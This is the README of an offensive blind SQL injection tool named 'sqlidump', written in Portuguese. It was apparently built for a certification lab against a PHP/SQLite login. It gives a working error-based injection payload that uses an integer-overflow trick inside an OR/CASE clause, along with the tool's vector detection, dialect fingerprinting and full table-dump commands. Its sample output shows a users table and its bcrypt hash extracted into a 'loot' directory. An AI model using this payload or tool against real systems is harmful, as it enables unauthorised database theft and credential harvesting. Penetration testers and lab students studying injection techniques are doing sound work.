# sqlidump — enumeração e dump por SQL injection cega

Faz o que o `sqlmap` faz de útil num CTF — aponta a URL, ele acha o vetor,
identifica o banco, navega o esquema e traz as linhas — sem as três coisas que
tornam o `sqlmap` ruim contra alvo que interessa preservar: volume imprevisível,
payloads de escrita por padrão e resultado que ninguém consegue conferir.

O irmão mais velho, `../blindsqli`, exige que você já saiba o oráculo, o dialeto
e a consulta. Aqui esses três são descobertos. O que **não** mudou: só leitura,
nada de stacked queries, e toda string extraída volta com a requisição que a
confirma.

Escrito na certificação (2026-08-03), contra um login PHP+SQLite em `10.10.0.30`
onde o `blindsqli` não conseguia trabalhar por dois motivos independentes — e os
dois viraram funcionalidade aqui.

## O alvo que motivou a ferramenta

`LoginController::store` concatena o e-mail na query (`WHERE email = '$email'`)
e termina **sempre** em `redirect("login")`: 302 com corpo vazio tanto para
usuário inexistente quanto para senha errada. Não há substring, tamanho nem
status que separe verdadeiro de falso — o `-detect` do `blindsqli` conclui "sem
injeção" e vai embora.

O que separa é o **erro**. O front controller captura `\Throwable` e responde
`die(http_response_code(500))`, então qualquer erro de SQL vira 500 em vez de
302. Basta uma expressão que estoure na avaliação:

```
x' OR CASE WHEN ({C}) THEN abs(-9223372036854775808) ELSE 0 END-- 
```

`abs()` do menor inteiro de 64 bits levanta *integer overflow* no SQLite.
Condição verdadeira → 500; falsa → 302. Oráculo binário perfeito, sem SLEEP
(que o SQLite não tem) e sem medir tempo.

A ferramenta acha isso sozinha em **16 requisições**:

```
$ ./sqlidump -u http://10.10.0.30/login -X POST -d 'email=FUZZ&password=a'
[*] detecção: 30 candidato(s)
[+] vetor: erro-sqlite
    template: x' OR CASE WHEN ({C}) THEN abs(-9223372036854775808) ELSE 0 END-- 
    oráculo:  status HTTP 500
    avaliação por linha confirmada com random()
[*] dialeto: sqlite
```

## As três verificações que a detecção faz

Separar `1=1` de `1=2` não basta. Cada candidato passa por três testes, e só é
aceito se sobreviver aos três:

| teste | pergunta | o que ele mata |
|---|---|---|
| separação | `1=1` e `1=2` produzem respostas diferentes? | páginas que não respondem à injeção |
| estabilidade | `1=1` e `2>1` produzem respostas **iguais** entre si? | eco do parâmetro lido como injeção |
| **profundidade** | `(random()*0)=0` é verdadeira e `=1` falsa? | oráculo curto-circuitado |

O terceiro é o que não existe em lugar nenhum e custou uma extração inteira para
aprender. `1=1` é constante: o otimizador a resolve antes de olhar qualquer
linha. Com um payload `AND`, o banco pára de avaliar assim que o literal do
parâmetro não casa com nenhuma linha — a condição real **nunca roda**. O oráculo
passa na sanidade e devolve falso para tudo que dependa de dado:

```
$ ./sqlidump ... -payload "x' AND CASE WHEN ({C}) THEN abs(…) ELSE 1 END-- " \
               -true-status 500 -count "SELECT COUNT(*) FROM users"
[!] o oráculo separa 1=1 de 1=2, mas condição dependente de dado não é avaliada.
[!] provável curto-circuito: troque AND por OR no -payload.
count:                 0
```

`random()` não é determinística, então nenhum otimizador a dobra: se ela
responde, a condição está mesmo sendo avaliada linha a linha. Por isso os
templates baseados em erro do catálogo usam `OR`, e por isso o aviso aparece
antes de o `0` enganar quem lê.

## O autoteste de dialeto

Segundo motivo pelo qual o `blindsqli` não servia: ele monta
`ASCII(SUBSTRING(...))`, que é MySQL. SQLite não tem `ASCII()` — tem `unicode()`.

Sob oráculo por erro isso não falha com barulho, falha **em silêncio**: a função
inexistente levanta erro, o erro é lido como "condição verdadeira", e a busca
binária de cada caractere converge para o topo da faixa. O `blindsqli` devolveu
o comprimento certo e 21 tils:

```
SELECT group_concat(name) FROM sqlite_master: ~~~~~~~~~~~~~~~~~~~~~  [NÃO VERIFICADO]
```

Antes de extrair qualquer coisa, o `sqlidump` pergunta se `unicode('A')=65` é
verdadeira **e** se `unicode('A')=66` é falsa. O par é obrigatório: uma pergunta
isolada, sob oráculo por erro, confirma qualquer dialeto. Dialeto errado morre
em 6 requisições, com o nome da função que não respondeu:

```
$ ./sqlidump ... -dialect mysql -q "SELECT group_concat(name) FROM sqlite_master"
[!] função de caractere do dialeto "mysql" não responde neste alvo
    (ascii(substring(('A'),1,1))) — o dialeto está errado ou a função não existe
```

A mesma técnica de par identifica o dialeto sozinha, testando `sqlite_version()`,
`len(@@version)`, `current_setting('server_version')` e `@@version` nessa ordem
(`@@version` por último: existe em MySQL **e** em MSSQL).

## Uso

```bash
# 1. só achar o vetor — imprime a linha pronta para reusar sem repagar a detecção
./sqlidump -u http://alvo/login -X POST -d 'email=FUZZ&password=a'

# 2. fingerprint + esquema
./sqlidump -u http://alvo/login -X POST -d 'email=FUZZ&password=a' -fp -tables

# 3. dump de uma tabela, gravando
./sqlidump -u http://alvo/login -X POST -d 'email=FUZZ&password=a' \
           -dump -T users -max-rows 0 -o loot/sqli/users.dump

# 4. oráculo já conhecido: pula a detecção
./sqlidump -u http://alvo/login -X POST -d 'email=FUZZ&password=a' \
  -payload "x' OR CASE WHEN ({C}) THEN abs(-9223372036854775808) ELSE 0 END-- " \
  -true-status 500 -dialect sqlite -dump -T users
```

| modo | efeito |
|---|---|
| (nenhum) | detecta o vetor e imprime a linha de extração |
| `-fp` | dialeto, versão, banco atual, usuário |
| `-dbs` / `-tables` / `-columns` | navegação do esquema (`-D`, `-T`) |
| `-dump` | linhas; `-D`/`-T`/`-C` recortam o alvo |
| `-dump-all` | todas as tabelas de todos os esquemas |
| `-q` / `-count` / `-rows` | expressão SQL arbitrária, inteiro, N linhas |

`-h` lista as flags. Com `-json`, emite NDJSON conforme `../EVENTOS.md`:
`finding` `sqli-boolean` com a linha completa em `cmds`, um `loot` **por tabela**
e `finding` `sqli-dump` quando grava.

## A saída, e por que ela tem dois formatos

Cada tabela vai para disco duas vezes, porque os leitores são diferentes:

| arquivo | para quê |
|---|---|
| `<db>.<tabela>.dump` | `INSERT`s — reimporta num banco de teste, e dá diff entre duas coletas |
| `<db>.<tabela>.json` | array de objetos, um por linha — é o que a tela carrega |

O evento `loot` de cada tabela leva o JSON no `preview` (cortado em 4000 bytes,
como o `supaprobe`) e o caminho do `.json` no `path`. É esse par que faz o painel
mostrar **a tabela desenhada**, com cabeçalho, `copiar como TSV` e o botão
*carregar arquivo completo* quando a amostra foi cortada — em vez da linha
`loot users (1274 B)`, que manda o operador abrir o log e rolar texto.

Três detalhes do JSON não são estética:

- **a ordem das colunas é a da tabela**, não a alfabética. A tela monta o
  cabeçalho na ordem em que as chaves aparecem, e um `map` em Go teria ordenado
  `apelido` antes de `id`. Por isso o JSON é montado à mão;
- **`NULL` sai como `null`**, não como string vazia nem como a marca interna;
- **uma linha por objeto.** Quando o preview é cortado no meio, sobra um `{` sem
  `}` — é assim que a tela sabe marcar *"amostra cortada"*. Tudo numa linha só,
  um corte viraria JSON inválido e a tabela sumiria da tela sem explicação.

`enum_test.go` fixa os três: o formato é contrato com a interface, não detalhe
interno.

## Custo

Extração cega custa 7 requisições por caractere, mais ~8 pelo comprimento e 1 de
verificação. Medido no alvo, com `-c 12`:

| trabalho | requisições | tempo |
|---|---|---|
| detecção do vetor + dialeto | 16 | 4 s |
| `-fp` + lista de tabelas | 367 | 31 s |
| dump de `users` (5 colunas, 1 linha, hash bcrypt de 60 chars) | 1.127 | 46 s |

`-max-rows` vale **50** por padrão — quem quer tudo pede `-max-rows 0`, por
escrito. `-maxreq` fecha um orçamento para a sessão inteira. `-delay` espaça por
worker. Ctrl+C encerra pelo `signal.NotifyContext`.

## Cuidados no formato do dump

1. **NULL não é string vazia.** Cada coluna vai embrulhada em `coalesce` com
   marca própria. O `||` do SQLite aniquila a linha inteira quando um valor é
   NULL; o `CONCAT_WS` do MySQL pula a coluna e desloca todas as seguintes.
2. **Coluna binária sai em `HEX()`.** Extrair blob pela faixa ASCII devolveria
   lixo silencioso.
3. **O separador é de um caractere.** Cada byte a mais custa 7 requisições por
   linha. Quando um valor contém o próprio separador a contagem de colunas não
   fecha, e a linha é marcada `[COLUNAS AMBÍGUAS]` em vez de sair com as colunas
   trocadas.
4. **`ORDER BY 1` por padrão.** Cada linha é uma requisição com OFFSET próprio;
   sem ordem determinística o servidor pode repetir uma linha e pular outra.
   `-no-order` desliga, e aí a ordem não é garantida.
5. **Enumeração item a item, nunca `GROUP_CONCAT`.** O limite de 1024 bytes do
   MySQL trunca a lista de tabelas sem avisar, e um dump com tabelas faltando é
   pior que um dump que falhou, porque parece completo.

## O que a enumeração inclui

`-tables` e `-dump` sem `-T` percorrem **tabelas e views** — uma view é dado
consultável como qualquer tabela, e costuma ser onde mora o join que interessa.
Ficam de fora só os objetos internos do motor (`sqlite_sequence`, `sqlite_stat*`,
índices), que guardam contadores e não dado de aplicação.

A consulta usada vai para o stderr a cada enumeração:

```
[*] enumerando por: SELECT name FROM sqlite_master WHERE type IN ('table','view') AND name NOT LIKE 'sqlite_%'
```

Isso é deliberado. Toda enumeração aplica algum filtro, e filtro invisível faz
uma lista incompleta se ler como *"o banco só tem isto"* — quem vê a cláusula
sabe na hora o que ficou de fora e pede o resto com `-q`.

## Limites conhecidos

- **Só leitura.** Não escreve, não testa stacked queries, não tenta
  `INTO OUTFILE`. Quando a escrita é o objetivo (foi o caso na ctf-03, em que
  um SQLi read-only virou escrita porque a conexão aceitava múltiplas
  instruções), o teste é manual e consciente.
- **Validado contra SQLite** (3.45.1, no alvo da certificação). Os dialetos
  MySQL, PostgreSQL e MSSQL estão implementados conforme a sintaxe de cada um,
  mas não foram exercidos contra servidor real nesta máquina — o autoteste de
  dialeto aborta com mensagem clara se alguma função não responder, então o modo
  de falha é barulhento, não silencioso.
- **Detecção por tempo é opt-in** (`-time-detect`). Fora dela, o catálogo não
  gasta os 2 s por sonda que um SLEEP custa.
- **`-detect` substitui o valor inteiro** do parâmetro. Quando a coluna só
  dispara com prefixo válido (`destination=DXB'…`), meça o oráculo à mão e passe
  `-payload` com o prefixo.
